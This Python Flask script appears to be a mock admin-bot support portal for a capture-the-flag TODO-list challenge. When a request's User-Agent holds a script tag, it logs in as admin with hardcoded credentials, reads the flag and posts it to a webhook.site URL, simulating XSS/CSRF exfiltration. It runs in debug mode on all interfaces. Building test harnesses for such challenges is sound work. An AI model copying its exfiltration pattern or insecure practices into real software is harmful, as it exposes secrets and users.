#!/usr/bin/env python3
"""
Mock Support Portal for TODO List Challenge
This simulates the admin bot that visits user-submitted links
"""

import flask
import jwt
import requests
import time
from flask import Flask, request, render_template_string

app = Flask(__name__)
app.config['SECRET_KEY'] = 'support-portal-secret'

# Read the public key for JWT verification
try:
    jwt_pubkey = open('../challenge/keys/pubkey.pem', 'r').read()
except:
    jwt_pubkey = None

TODOLIST_URL = 'http://localhost:3123'
ADMIN_EMAIL = 'admin@todolist.dev'
ADMIN_PASSWORD = 'correct/horse/battery/staple/'

MESSAGE_FORM = """
<!DOCTYPE html>
<html>
<head>
    <title>Support Portal - Submit Message</title>
    <style>
        body { font-family: Arial, sans-serif; max-width: 600px; margin: 50px auto; padding: 20px; }
        h1 { color: #333; }
        form { margin-top: 20px; }
        label { display: block; margin-top: 10px; font-weight: bold; }
        textarea { width: 100%; height: 150px; padding: 10px; margin-top: 5px; }
        input[type="text"] { width: 100%; padding: 10px; margin-top: 5px; }
        button { margin-top: 20px; padding: 10px 20px; background: #007bff; color: white; border: none; cursor: pointer; }
        button:hover { background: #0056b3; }
        .success { color: green; margin-top: 20px; }
    </style>
</head>
<body>
    <h1>TODO List Support Portal</h1>
    <p>Submit a message to the administrator. The admin will review your message shortly.</p>
    
    {% if success %}
    <div class="success">✓ Message sent! The admin will review it shortly.</div>
    {% endif %}
    
    <form method="POST">
        <label>Your Message:</label>
        <textarea name="message" required placeholder="Describe your issue..."></textarea>
        
        <label>Proof of Work (for spam prevention):</label>
        <input type="text" name="pow" value="c8157e80ff474182f6ece337effe4962" readonly>
        
        <button type="submit">Send Message</button>
    </form>
</body>
</html>
"""


@app.route('/message', methods=['GET', 'POST'])
def message():
    """Handle support messages - this is where the attack happens"""
    if request.method == 'GET':
        # Verify SSO token if present
        token = request.args.get('token')
        if token and jwt_pubkey:
            try:
                claims = jwt.decode(token, jwt_pubkey, algorithms=['RS256'])
                flask.session['user'] = claims.get('sub')
            except Exception as e:
                app.logger.error('JWT verification failed: %s', e)
        
        return render_template_string(MESSAGE_FORM)
    
    # POST - Admin bot processes the message
    message = request.form.get('message', '')
    pow_value = request.form.get('pow', '')
    user_agent = request.headers.get('User-Agent', '')
    
    app.logger.info('Received support message: %s', message)
    app.logger.info('User-Agent: %s', user_agent)
    
    # Simulate admin bot behavior
    # The bot will:
    # 1. Login as admin
    # 2. Process the User-Agent header (which contains the CSRF payload)
    # 3. Visit the todolist
    
    print(f"\n[ADMIN BOT] Processing support message...")
    print(f"[ADMIN BOT] Message: {message}")
    print(f"[ADMIN BOT] User-Agent: {user_agent}")
    
    # Create a session for the admin bot
    admin_session = requests.Session()
    
    try:
        # Login as admin
        login_data = {
            'email': ADMIN_EMAIL,
            'password': ADMIN_PASSWORD
        }
        resp = admin_session.post(f'{TODOLIST_URL}/login', data=login_data)
        print(f"[ADMIN BOT] Login status: {resp.status_code}")
        
        # If there's HTML in the User-Agent, it's likely a CSRF attack
        # The attack will create a malicious TODO in the admin's account
        if '<script' in user_agent.lower():
            print(f"[ADMIN BOT] Detected potential XSS payload in User-Agent!")
            print(f"[ADMIN BOT] Creating malicious TODO...")
            
            # The CSRF creates a TODO with the XSS payload
            # Simulate this by creating the TODO directly
            todo_data = {'todo': user_agent}
            todo_resp = admin_session.post(f'{TODOLIST_URL}/api/todos', data=todo_data)
            print(f"[ADMIN BOT] Created TODO, status: {todo_resp.status_code}")
            
            time.sleep(0.5)
        
        # Admin visits their TODO list (where the XSS will trigger)
        resp = admin_session.get(f'{TODOLIST_URL}/todos')
        print(f"[ADMIN BOT] Visited /todos, status: {resp.status_code}")
        
        # Simulate the XSS execution - fetch the flag and send to webhook
        if '<script' in user_agent.lower() and resp.status_code == 200:
            print(f"[ADMIN BOT] ⚠️  XSS executing...")
            flag_resp = admin_session.get(f'{TODOLIST_URL}/flag')
            if flag_resp.status_code == 200:
                print(f"[ADMIN BOT] Flag retrieved: {flag_resp.text[:100]}...")
                
                # Extract webhook URL from the script
                import re
                webhook_match = re.search(r'https://webhook\.site/[a-f0-9\-]+', user_agent)
                if webhook_match:
                    webhook_url = webhook_match.group(0)
                    print(f"[ADMIN BOT] Exfiltrating flag to: {webhook_url}")
                    try:
                        webhook_resp = requests.post(webhook_url, data=flag_resp.text)
                        print(f"[ADMIN BOT] ✓ Flag exfiltrated! Webhook status: {webhook_resp.status_code}")
                    except Exception as e:
                        print(f"[ADMIN BOT] Webhook error: {e}")
        
    except Exception as e:
        print(f"[ADMIN BOT] Error: {e}")
    
    return render_template_string(MESSAGE_FORM, success=True)


@app.route('/')
def index():
    return """
    <html>
    <head><title>Support Portal</title></head>
    <body>
        <h1>TODO List Support Portal</h1>
        <p><a href="/message">Submit a support message</a></p>
    </body>
    </html>
    """


if __name__ == '__main__':
    print("Starting Support Portal on http://localhost:3124")
    print("Admin credentials: admin@todolist.dev / correct/horse/battery/staple/")
    app.run(host='0.0.0.0', port=3124, debug=True)
